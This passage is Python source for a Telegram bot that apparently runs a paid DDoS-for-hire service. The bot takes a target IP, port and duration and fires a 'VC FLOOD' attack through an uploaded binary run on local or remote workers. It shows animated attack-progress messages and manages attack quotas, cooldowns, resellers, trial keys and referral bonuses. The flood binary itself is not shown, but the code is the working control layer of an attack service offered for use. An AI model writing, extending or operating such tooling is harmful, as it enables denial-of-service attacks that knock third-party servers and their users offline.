        log_activity(user_id, "set_welcome_message", welcome_msg)
    
    # Custom cooldown
    elif step == "set_cooldown_custom":
        try:
            cooldown = int(text.strip())
            set_setting('cooldown_duration', str(cooldown))
            
            del temp_data[user_id]
            reply_markup = get_main_keyboard(user_id)
            
            await update.message.reply_text(
                f"✅ **COOLDOWN UPDATED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"New cooldown: {cooldown}s",
                reply_markup=reply_markup
            )
            
            log_activity(user_id, "set_cooldown", f"Set to {cooldown}s")
        except ValueError:
            await update.message.reply_text("❌ Invalid value. Send a number:")
    
    # Custom max attacks
    elif step == "set_maxattacks_custom":
        try:
            max_attacks = int(text.strip())
            set_setting('max_attacks', str(max_attacks))
            
            del temp_data[user_id]
            reply_markup = get_main_keyboard(user_id)
            
            await update.message.reply_text(
                f"✅ **MAX ATTACKS UPDATED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"New limit: {max_attacks}",
                reply_markup=reply_markup
            )
            
            log_activity(user_id, "set_max_attacks", f"Set to {max_attacks}")
        except ValueError:
            await update.message.reply_text("❌ Invalid value. Send a number:")
    
    # Custom concurrent
    elif step == "set_concurrent_custom":
        try:
            concurrent = int(text.strip())
            set_setting('max_concurrent_attacks', str(concurrent))
            
            del temp_data[user_id]
            reply_markup = get_main_keyboard(user_id)
            
            await update.message.reply_text(
                f"✅ **MAX CONCURRENT UPDATED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"New limit: {concurrent}",
                reply_markup=reply_markup
            )
            
            log_activity(user_id, "set_max_concurrent", f"Set to {concurrent}")
        except ValueError:
            await update.message.reply_text("❌ Invalid value. Send a number:")
    
    # Custom auto-ban threshold
    elif step == "set_autoban_custom":
        try:
            threshold = int(text.strip())
            set_setting('auto_ban_threshold', str(threshold))
            
            del temp_data[user_id]
            reply_markup = get_main_keyboard(user_id)
            
            await update.message.reply_text(
                f"✅ **AUTO-BAN THRESHOLD UPDATED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"New threshold: {threshold}",
                reply_markup=reply_markup
            )
            
            log_activity(user_id, "set_auto_ban", f"Set to {threshold}")
        except ValueError:
            await update.message.reply_text("❌ Invalid value. Send a number:")
    
    # Custom referral bonus
    elif step == "set_refbonus_custom":
        try:
            bonus = int(text.strip())
            set_setting('referral_bonus_days', str(bonus))
            
            del temp_data[user_id]
            reply_markup = get_main_keyboard(user_id)
            
            await update.message.reply_text(
                f"✅ **REFERRAL BONUS UPDATED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"New bonus: {bonus} days",
                reply_markup=reply_markup
            )
            
            log_activity(user_id, "set_referral_bonus", f"Set to {bonus} days")
        except ValueError:
            await update.message.reply_text("❌ Invalid value. Send a number:")

# ==================== CALLBACK QUERY HANDLER ====================

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle inline button callbacks"""
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    data = query.data
    
    # Cancel operation
    if data == "cancel_operation":
        if user_id in temp_data:
            del temp_data[user_id]
        reply_markup = get_main_keyboard(user_id)
        await query.message.edit_text("↩️ **Returned to main menu.**")
        await query.message.reply_text("Select an option below 👇", reply_markup=reply_markup)
        return
    
    # Duration button — attack step 3/3
    if data.startswith("dur_"):
        duration = int(data.split("_")[1])

        if user_id not in temp_data or temp_data[user_id].get("step") != "attack_duration":
            await query.message.edit_text("❌ **SESSION EXPIRED** — Please start attack again.")
            return

        ip = temp_data[user_id]["ip"]
        port = temp_data[user_id]["port"]
        method = ATTACK_METHODS[0]  # VC FLOOD

        del temp_data[user_id]

        # Fire the attack
        can_start, err_msg = can_start_attack(user_id)
        if not can_start:
            reply_markup = get_main_keyboard(user_id)
            await query.message.edit_text(err_msg)
            await query.message.reply_text("Use buttons to continue:", reply_markup=reply_markup)
            return

        if not runner_neo_ready():
            reply_markup = get_main_keyboard(user_id)
            await query.message.edit_text("❌ **BINARY MISSING**\nOwner: Owner Panel → 📤 Upload Binary.")
            await query.message.reply_text("Use buttons to continue:", reply_markup=reply_markup)
            return

        if not LOCAL_RUNNER and not workers_online():
            reply_markup = get_main_keyboard(user_id)
            await query.message.edit_text(
                "⚠️ **NO WORKER ONLINE**\nWorker chalado (VPS/PC/Termux pe `worker.py`).")
            await query.message.reply_text("Use buttons to continue:", reply_markup=reply_markup)
            return

        attack_id = f"atk_{user_id}_{int(time.time())}"
        start_attack(attack_id, ip, port, duration, user_id, method)

        runner_ok, runner_body = trigger_attack(ip, port, duration, method, user_id)
        success_count = 1 if runner_ok else 0
        if not runner_ok:
            logger.error(f"Runner did not start: {runner_body}")

        user_limit = get_user_attack_limit(user_id)
        user_count = get_user_attack_count(user_id)
        remaining = max(0, user_limit - user_count)
        cooldown_dur = int(get_setting('cooldown_duration', '40'))

        CB_ANIM_FRAMES = ["⚡", "🔴", "💥", "🔴"]

        def make_timer_bar(elapsed, total):
            filled = int((elapsed / total) * 10)
            return "🟥" * filled + "⬜" * (10 - filled)

        def build_attack_msg_cb(remaining_time, elapsed, frame_idx):
            icon = CB_ANIM_FRAMES[frame_idx % len(CB_ANIM_FRAMES)]
            pct = int((elapsed / max(duration, 1)) * 100)
            return (
                f"╔══════════════════════╗\n"
                f"║  {icon} 𝗔𝗧𝗧𝗔𝗖𝗞 𝗥𝗨𝗡𝗡𝗜𝗡𝗚...  {icon}  ║\n"
                f"╚══════════════════════╝\n\n"
                f"🎯 **Target ›** `{ip}:{port}`\n"
                f"⚡ **Method ›** `{method}`\n"
                f"🖥️ **Servers ›** `{success_count}` active\n\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"⏱️ **Time Left ›** `{remaining_time}s`\n"
                f"{make_timer_bar(elapsed, duration)} {pct}%\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
                f"🎯 **Attacks Left ›** {remaining}/{user_limit}"
            )

        reply_markup = get_main_keyboard(user_id)
        sent_msg = await query.message.reply_text(
            build_attack_msg_cb(duration, 0, 0),
            reply_markup=reply_markup
        )

        await query.message.edit_text(
            f"╔══════════════════════╗\n"
            f"║  ✅ 𝗔𝗧𝗧𝗔𝗖𝗞 𝗟𝗔𝗨𝗡𝗖𝗛𝗘𝗗  ✅  ║\n"
            f"╚══════════════════════╝\n"
            f"🎯 `{ip}:{port}` ⏰ {duration}s 🖥️ {success_count} servers"
        )

        log_activity(user_id, "start_attack", f"Attack {attack_id} on {ip}:{port}")

        def auto_finish():
            import asyncio
            start_ts = time.time()
            update_interval = min(10, duration // 3) or 5
            elapsed = 0
            frame = 0
            while elapsed < duration:
                time.sleep(update_interval)
                elapsed = int(time.time() - start_ts)
                elapsed = min(elapsed, duration)
                remaining_time = max(0, duration - elapsed)
                frame += 1
                try:
                    loop = asyncio.new_event_loop()
                    loop.run_until_complete(
                        sent_msg.edit_text(build_attack_msg_cb(remaining_time, elapsed, frame))
                    )
                    loop.close()
                except Exception:
                    pass
                if remaining_time <= 0:
                    break

            finish_attack(attack_id, 100, success_count)
            try:
                loop = asyncio.new_event_loop()
                loop.run_until_complete(
                    sent_msg.edit_text(
                        f"╔══════════════════════╗\n"
                        f"║  ✅ 𝗔𝗧𝗧𝗔𝗖𝗞 𝗖𝗢𝗠𝗣𝗟𝗘𝗧𝗘𝗗  ✅  ║\n"
                        f"╚══════════════════════╝\n\n"
                        f"🎯 **Target ›** `{ip}:{port}`\n"
                        f"⚡ **Method ›** `{method}`\n"
                        f"🖥️ **Servers ›** `{success_count}`\n\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━\n"
                        f"⏱️ **Duration ›** `{duration}s` ✅\n"
                        f"🟥🟥🟥🟥🟥🟥🟥🟥🟥🟥 100%\n"
                        f"⏳ **Cooldown ›** `{cooldown_dur}s`\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
                        f"🎯 **Attacks Left ›** {remaining}/{user_limit}"
                    )
                )
                loop.close()
                # Delete completion msg after cooldown
                time.sleep(cooldown_dur)
                loop2 = asyncio.new_event_loop()
                loop2.run_until_complete(sent_msg.delete())
                loop2.close()
            except Exception:
                pass

        threading.Thread(target=auto_finish, daemon=True).start()
        return

    # Stop attack
    if data.startswith("stop_attack_"):
        attack_id = data.replace("stop_attack_", "")
        
        if attack_id in current_attacks:
            total_stopped = 0
            
            total_stopped = stop_on_runner()
            
            stop_attack(attack_id)
            
            await query.message.edit_text(
                f"╔══════════════════════╗\n"
                f"║  ⛔ 𝗔𝗧𝗧𝗔𝗖𝗞 𝗦𝗧𝗢𝗣𝗣𝗘𝗗  ⛔  ║\n"
                f"╚══════════════════════╝\n\n"
                f"✅ Attack has been terminated.\n"
                f"🔴 Runner stopped: `{total_stopped}`"
            )
            
            log_activity(user_id, "stop_attack", f"Stopped attack {attack_id}")
        else:
            await query.message.edit_text(
                "❌ **Attack not found.**\nIt may have already completed."
            )
    
    elif data == "stop_all_attacks":
        total_stopped = 0
        
        total_stopped = stop_on_runner()
        
        for attack_id in list(current_attacks.keys()):
            stop_attack(attack_id)
        
        await query.message.edit_text(
            f"╔══════════════════════╗\n"
            f"║  ⛔ 𝗔𝗟𝗟 𝗦𝗧𝗢𝗣𝗣𝗘𝗗  ⛔  ║\n"
            f"╚══════════════════════╝\n\n"
            f"✅ All attacks terminated.\n"
            f"🔴 Runner stopped: `{total_stopped}`"
        )
        
        log_activity(user_id, "stop_all_attacks", f"Stopped all attacks")
    
    # Add user days selection
    elif data.startswith("days_"):
        days_str = data.split("_")[1]
        
        if user_id not in temp_data:
            await query.message.edit_text("❌ **SESSION EXPIRED**")
            return
        
        new_user_id = temp_data[user_id]["new_user_id"]
        
        if days_str == "custom":
            temp_data[user_id]["step"] = "add_user_custom_days"
            await query.message.edit_text(
                f"➕ **ADD USER - CUSTOM DAYS**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"✅ User ID: `{new_user_id}`\n\n"
                f"Send number of days:\n\nExample: `15` or `60`"
            )
            return
        
        days = int(days_str)
        
        del temp_data[user_id]
        
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        
        # Remove from pending
        cursor.execute('DELETE FROM pending_users WHERE user_id = ?', (new_user_id,))
        
        # Add to users
        if days == 0:
            expiry = "LIFETIME"
        else:
            expiry = str(time.time() + (days * 24 * 60 * 60))
        
        ref_code = generate_referral_code()
        cursor.execute('''
            INSERT OR REPLACE INTO users (user_id, username, role, expiry, added_by, added_date, referral_code)
            VALUES (?, ?, ?, ?, ?, ?, ?)
        ''', (new_user_id, f"user_{new_user_id}", "user", expiry, user_id, 
              datetime.now().strftime("%Y-%m-%d %H:%M:%S"), ref_code))
        
        conn.commit()
        conn.close()
        
        reply_markup = get_main_keyboard(user_id)
        duration_text = "Lifetime" if days == 0 else f"{days} days"
        
        await query.message.edit_text(
            f"✅ **USER ADDED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"User ID: `{new_user_id}`\n"
            f"Duration: {duration_text}"
        )
        await query.message.reply_text("Use buttons to continue:", reply_markup=reply_markup)
        
        log_activity(user_id, "add_user", f"Added user {new_user_id} for {duration_text}")
        
        # Notify user
        try:
            await context.bot.send_message(
                chat_id=new_user_id,
                text=f"✅ **ACCESS APPROVED!**\n━━━━━━━━━━━━━━━━━━━━\nYour access has been approved for {duration_text}."
            )
        except:
            pass
    
    # Cooldown settings
    elif data.startswith("cooldown_"):
        value = data.split("_")[1]
        
        if value == "custom":
            temp_data[user_id] = {"step": "set_cooldown_custom"}
            await query.message.edit_text(
                "⏱️ **SET CUSTOM COOLDOWN**\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "Send cooldown duration in seconds:\n\nExample: `45`"
            )
            return
        
        cooldown = int(value)
        set_setting('cooldown_duration', str(cooldown))
        
        await query.message.edit_text(
            f"✅ **COOLDOWN UPDATED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"New cooldown: {cooldown}s"
        )
        
        log_activity(user_id, "set_cooldown", f"Set to {cooldown}s")
    
    # Max attacks settings
    elif data.startswith("maxattacks_"):
        value = data.split("_")[1]
        
        if value == "custom":
            temp_data[user_id] = {"step": "set_maxattacks_custom"}
            await query.message.edit_text(
                "🎯 **SET CUSTOM MAX ATTACKS**\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "Send max attacks per user:\n\nExample: `75`"
            )
            return
        
        max_attacks = int(value)
        set_setting('max_attacks', str(max_attacks))
        
        display = "Unlimited" if max_attacks >= 999999 else str(max_attacks)
        await query.message.edit_text(
            f"✅ **MAX ATTACKS UPDATED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"New limit: {display}"
        )
        
        log_activity(user_id, "set_max_attacks", f"Set to {max_attacks}")
    
    # Max concurrent settings
    elif data.startswith("concurrent_"):
        value = data.split("_")[1]
        
        if value == "custom":
            temp_data[user_id] = {"step": "set_concurrent_custom"}
            await query.message.edit_text(
                "🚀 **SET CUSTOM MAX CONCURRENT**\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "Send max concurrent attacks:\n\nExample: `7`"
            )
            return
        
        concurrent = int(value)
        set_setting('max_concurrent_attacks', str(concurrent))
        
        await query.message.edit_text(
            f"✅ **MAX CONCURRENT UPDATED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"New limit: {concurrent}"
        )
        
        log_activity(user_id, "set_max_concurrent", f"Set to {concurrent}")
    
    # Auto-ban threshold settings
    elif data.startswith("autoban_"):
        value = data.split("_")[1]
        
        if value == "custom":
            temp_data[user_id] = {"step": "set_autoban_custom"}
            await query.message.edit_text(
                "🚫 **SET CUSTOM AUTO-BAN THRESHOLD**\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "Send failed attacks before auto-ban:\n\nExample: `7`"
            )
            return
        
        threshold = int(value)
        set_setting('auto_ban_threshold', str(threshold))
        
        display = "Disabled" if threshold >= 999999 else str(threshold)
        await query.message.edit_text(
            f"✅ **AUTO-BAN THRESHOLD UPDATED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"New threshold: {display}"
        )
        
        log_activity(user_id, "set_auto_ban", f"Set to {threshold}")
    
    # Rate limit settings
    elif data.startswith("ratelimit_"):
        value = int(data.split("_")[1])
        set_setting('rate_limit_seconds', str(value))
        
        await query.message.edit_text(
            f"✅ **RATE LIMIT UPDATED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"New rate limit: {value}s"
        )
        
        log_activity(user_id, "set_rate_limit", f"Set to {value}s")
    
    # Referral bonus settings
    elif data.startswith("refbonus_"):
        value = data.split("_")[1]
        
        if value == "custom":
            temp_data[user_id] = {"step": "set_refbonus_custom"}
            await query.message.edit_text(
                "🎁 **SET CUSTOM REFERRAL BONUS**\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "Send bonus days per referral:\n\nExample: `5`"
            )
            return
        
        bonus = int(value)
        set_setting('referral_bonus_days', str(bonus))
        
        await query.message.edit_text(
            f"✅ **REFERRAL BONUS UPDATED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"New bonus: {bonus} days per referral"
        )
        
        log_activity(user_id, "set_referral_bonus", f"Set to {bonus} days")
    
    # Owner role selection
    elif data.startswith("owner_role_"):
        role = data.replace("owner_role_", "")
        
        if user_id not in temp_data:
            await query.message.edit_text("❌ **SESSION EXPIRED**")
            return
        
        temp_data[user_id]["owner_role"] = role
        temp_data[user_id]["step"] = "add_owner_username"
        
        await query.message.edit_text(
            f"👑 **ADD OWNER - STEP 3/3**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"✅ User ID: `{temp_data[user_id]['owner_id']}`\n"
            f"✅ Role: {role}\n\n"
            f"Send username:\n\nExample: `john`"
        )
    
    # Trial key generation
    elif data.startswith("trial_"):
        hours = int(data.split("_")[1])
        
        key = f"TRL-{''.join(random.choices(string.ascii_uppercase + string.digits, k=12))}"
        expiry = time.time() + (hours * 3600)
        
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute('''
            INSERT INTO trial_keys (key, hours, expiry, created_at, created_by)
            VALUES (?, ?, ?, ?, ?)
        ''', (key, hours, expiry, time.time(), user_id))
        conn.commit()
        conn.close()
        
        await query.message.edit_text(
            f"🔑 **TRIAL KEY GENERATED**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Key: `{key}`\n"
            f"Duration: {hours} hours\n\n"
            f"Users can redeem with:\n`/redeem {key}`"
        )
        
        log_activity(user_id, "generate_trial", f"Generated {hours}h trial key")

# ==================== ADDITIONAL HANDLERS ====================

async def broadcast_start(update: Update, user_id):
    """Start broadcast message"""
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    temp_data[user_id] = {"step": "broadcast_message"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "📢 **BROADCAST MESSAGE**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Send the message to broadcast to all users:",
        reply_markup=reply_markup
    )

async def upload_binary_start(update: Update, user_id):
    """Start binary upload"""
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    temp_data[user_id] = {"step": "binary_upload"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "📤 **UPLOAD BINARY**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Send the binary file to upload to all repositories:",
        reply_markup=reply_markup
    )

async def add_owner_start(update: Update, user_id):
    """Start add owner process"""
    if not is_primary_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED** - Primary owner only")
        return
    
    temp_data[user_id] = {"step": "add_owner_id"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "👑 **ADD OWNER - STEP 1/3**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Send the user ID to make owner:\n\n"
        "Example: `123456789`",
        reply_markup=reply_markup
    )

async def remove_owner_start(update: Update, user_id):
    """Start remove owner process"""
    if not is_primary_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED** - Primary owner only")
        return
    
    temp_data[user_id] = {"step": "remove_owner_id"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "🗑️ **REMOVE OWNER**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Send the user ID to remove from owners:\n\n"
        "Example: `123456789`",
        reply_markup=reply_markup
    )

async def add_reseller_start(update: Update, user_id):
    """Start add reseller process"""
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    temp_data[user_id] = {"step": "add_reseller_id"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "💰 **ADD RESELLER - STEP 1/2**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Send the user ID to make reseller:\n\n"
        "Example: `123456789`",
        reply_markup=reply_markup
    )

async def show_resellers_list(update: Update, user_id):
    """Show list of resellers"""
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT user_id, username, total_attacks FROM users WHERE role = "reseller"')
    resellers = cursor.fetchall()
    conn.close()
    
    if not resellers:
        await update.message.reply_text("📭 **NO RESELLERS FOUND**")
        return
    
    message = "💰 **RESELLERS LIST**\n━━━━━━━━━━━━━━━━━━━━\n\n"
    for uid, uname, attacks in resellers:
        message += f"• `{uid}` - @{uname}\n  Attacks: {attacks}\n\n"
    
    await update.message.reply_text(message)

async def show_owners_list(update: Update, user_id):
    """Show list of owners"""
    if not is_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('SELECT user_id, username, role FROM users WHERE role LIKE "%owner%"')
    owners = cursor.fetchall()
    conn.close()
    
    if not owners:
        await update.message.reply_text("📭 **NO OWNERS FOUND**")
        return
    
    message = "👑 **OWNERS LIST**\n━━━━━━━━━━━━━━━━━━━━\n\n"
    for uid, uname, role in owners:
        role_icon = "👑" if role == "primary_owner" else "🔱" if role == "owner" else "⚜️"
        message += f"{role_icon} `{uid}` - @{uname} ({role})\n"
    
    await update.message.reply_text(message)

async def restore_database_start(update: Update, user_id):
    """Start database restore"""
    if not is_primary_owner(user_id):
        await update.message.reply_text("⚠️ **ACCESS DENIED** - Primary owner only")
        return
    
    temp_data[user_id] = {"step": "restore_database"}
    reply_markup = get_cancel_keyboard()
    await update.message.reply_text(
        "♻️ **RESTORE DATABASE**\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "⚠️ **WARNING:** This will overwrite current database!\n\n"
        "Send the backup database file (.db file):",
        reply_markup=reply_markup
    )

async def set_cooldown_start(update: Update, user_id):
    """Set cooldown duration"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    keyboard = [
        [InlineKeyboardButton("10s", callback_data="cooldown_10"),
         InlineKeyboardButton("20s", callback_data="cooldown_20"),
         InlineKeyboardButton("30s", callback_data="cooldown_30")],
        [InlineKeyboardButton("40s", callback_data="cooldown_40"),
         InlineKeyboardButton("60s", callback_data="cooldown_60"),
         InlineKeyboardButton("120s", callback_data="cooldown_120")],
        [InlineKeyboardButton("Custom", callback_data="cooldown_custom"),
         InlineKeyboardButton("❌ Cancel", callback_data="cancel_operation")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    current = get_setting('cooldown_duration', '40')
    await update.message.reply_text(
        f"⏱️ **SET COOLDOWN**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Current: {current}s\n\n"
        f"Select new cooldown duration:",
        reply_markup=reply_markup
    )

async def set_max_attacks_start(update: Update, user_id):
    """Set max attacks"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    keyboard = [
        [InlineKeyboardButton("10", callback_data="maxattacks_10"),
         InlineKeyboardButton("25", callback_data="maxattacks_25"),
         InlineKeyboardButton("50", callback_data="maxattacks_50")],
        [InlineKeyboardButton("100", callback_data="maxattacks_100"),
         InlineKeyboardButton("Unlimited", callback_data="maxattacks_999999")],
        [InlineKeyboardButton("Custom", callback_data="maxattacks_custom"),
         InlineKeyboardButton("❌ Cancel", callback_data="cancel_operation")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    current = get_setting('max_attacks', '40')
    await update.message.reply_text(
        f"🎯 **SET MAX ATTACKS**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Current: {current}\n\n"
        f"Select new maximum attacks per user:",
        reply_markup=reply_markup
    )

async def set_max_concurrent_start(update: Update, user_id):
    """Set max concurrent attacks"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    keyboard = [
        [InlineKeyboardButton("1", callback_data="concurrent_1"),
         InlineKeyboardButton("2", callback_data="concurrent_2"),
         InlineKeyboardButton("3", callback_data="concurrent_3")],
        [InlineKeyboardButton("5", callback_data="concurrent_5"),
         InlineKeyboardButton("10", callback_data="concurrent_10")],
        [InlineKeyboardButton("Custom", callback_data="concurrent_custom"),
         InlineKeyboardButton("❌ Cancel", callback_data="cancel_operation")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    current = get_setting('max_concurrent_attacks', '3')
    await update.message.reply_text(
        f"🚀 **SET MAX CONCURRENT ATTACKS**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Current: {current}\n\n"
        f"Select new maximum concurrent attacks:",
        reply_markup=reply_markup
    )

async def set_auto_ban_start(update: Update, user_id):
    """Set auto-ban threshold"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    keyboard = [
        [InlineKeyboardButton("3", callback_data="autoban_3"),
         InlineKeyboardButton("5", callback_data="autoban_5"),
         InlineKeyboardButton("10", callback_data="autoban_10")],
        [InlineKeyboardButton("Disabled", callback_data="autoban_999999")],
        [InlineKeyboardButton("Custom", callback_data="autoban_custom"),
         InlineKeyboardButton("❌ Cancel", callback_data="cancel_operation")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    current = get_setting('auto_ban_threshold', '5')
    await update.message.reply_text(
        f"🚫 **SET AUTO-BAN THRESHOLD**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Current: {current}\n\n"
        f"Select failed attacks before auto-ban:",
        reply_markup=reply_markup
    )

async def set_welcome_message_start(update: Update, user_id):
    """Set welcome message"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    temp_data[user_id] = {"step": "set_welcome_message"}
    reply_markup = get_cancel_keyboard()
    
    current = get_setting('welcome_message', 'Welcome to the Bot! 🚀')
    await update.message.reply_text(
        f"💬 **SET WELCOME MESSAGE**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Current: {current}\n\n"
        f"Send new welcome message:",
        reply_markup=reply_markup
    )

async def set_rate_limit_start(update: Update, user_id):
    """Set rate limit"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    keyboard = [
        [InlineKeyboardButton("2s", callback_data="ratelimit_2"),
         InlineKeyboardButton("5s", callback_data="ratelimit_5"),
         InlineKeyboardButton("10s", callback_data="ratelimit_10")],
        [InlineKeyboardButton("30s", callback_data="ratelimit_30"),
         InlineKeyboardButton("60s", callback_data="ratelimit_60")],
        [InlineKeyboardButton("❌ Cancel", callback_data="cancel_operation")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    current = get_setting('rate_limit_seconds', '5')
    await update.message.reply_text(
        f"⏰ **SET RATE LIMIT**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Current: {current}s\n\n"
        f"Select new rate limit:",
        reply_markup=reply_markup
    )

async def set_referral_bonus_start(update: Update, user_id):
    """Set referral bonus days"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    keyboard = [
        [InlineKeyboardButton("1 Day", callback_data="refbonus_1"),
         InlineKeyboardButton("3 Days", callback_data="refbonus_3"),
         InlineKeyboardButton("7 Days", callback_data="refbonus_7")],
        [InlineKeyboardButton("15 Days", callback_data="refbonus_15"),
         InlineKeyboardButton("30 Days", callback_data="refbonus_30")],
        [InlineKeyboardButton("Custom", callback_data="refbonus_custom"),
         InlineKeyboardButton("❌ Cancel", callback_data="cancel_operation")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    current = get_setting('referral_bonus_days', '3')
    await update.message.reply_text(
        f"🎁 **SET REFERRAL BONUS**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Current: {current} days\n\n"
        f"Select bonus days for each referral:",
        reply_markup=reply_markup
    )

async def show_cleanup_settings(update: Update, user_id):
    """Show cleanup settings"""
    if not (is_owner(user_id) or is_admin(user_id)):
        await update.message.reply_text("⚠️ **ACCESS DENIED**")
        return
    
    message = (
        "🧹 **CLEANUP SETTINGS**\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        "📋 **Automatic Cleanup:**\n"
        "• Attack logs: 30 days\n"
        "• Activity logs: 30 days\n"
        "• Expired users: Daily check\n\n"
        "⏰ **Schedule:**\n"
        "• Old data cleanup: Daily 00:00\n"
        "• Expired users: Daily 01:00\n"
        "• Scheduled attacks: Every 5 minutes\n"
        "• Renewal reminders: Daily 12:00\n\n"
        "✅ All cleanup tasks are running automatically."
    )
    
    await update.message.reply_text(message)

async def remove_token_start(update: Update, user_id):
    await add_token_start(update, user_id)


async def auto_rotate_tokens_handler(update: Update, user_id):
    await add_token_start(update, user_id)


async def set_token_priority_start(update: Update, user_id):
    await add_token_start(update, user_id)


async def remove_expired_tokens_handler(update: Update, user_id):
    await add_token_start(update, user_id)

# ==================== FILE HANDLER ====================

async def handle_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle file uploads"""
    user_id = update.effective_user.id
    
    if user_id not in temp_data:
        return
    
    step = temp_data[user_id].get("step")
    
    # Binary upload (stored locally + in DB, no GitHub)
    if step == "binary_upload":
        await update.message.reply_text("📥 **DOWNLOADING BINARY...**")

        try:
            file = await update.message.document.get_file()
            file_path = f"temp_binary_{user_id}.bin"
            await file.download_to_drive(file_path)

            with open(file_path, 'rb') as f:
                binary_content = f.read()

            ok = save_binary_file(binary_content)
            os.remove(file_path)

            del temp_data[user_id]
            reply_markup = get_main_keyboard(user_id)

            if ok:
                st = runner_status()
                mode_txt = "local (isi host se)" if LOCAL_RUNNER else "worker (traffic worker se jayega)"
                await update.message.reply_text(
                    f"✅ **BINARY READY**\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"📦 Size: {st['size'] // 1024} KB\n"
                    f"🖥️ Mode: {mode_txt}\n"
                    f"👷 Workers online: {st.get('workers_online', 0)}\n"
                    f"✅ Worker binary khud download kar lega",
                    reply_markup=reply_markup
                )
                log_activity(user_id, "upload_binary", f"Stored binary {st['size']} bytes")
            else:
                await update.message.reply_text("❌ **BINARY SAVE FAILED**", reply_markup=reply_markup)
        except Exception as e:
            await update.message.reply_text(f"❌ **ERROR**\n{str(e)}")
    
    # Import users
    elif step == "import_users":
        await update.message.reply_text("📥 **IMPORTING USERS...**")
        
        try:
            file = await update.message.document.get_file()
            file_path = f"temp_import_{user_id}.csv"
            await file.download_to_drive(file_path)
            
            imported, skipped = import_users_csv(file_path)
            
            os.remove(file_path)
            
            del temp_data[user_id]
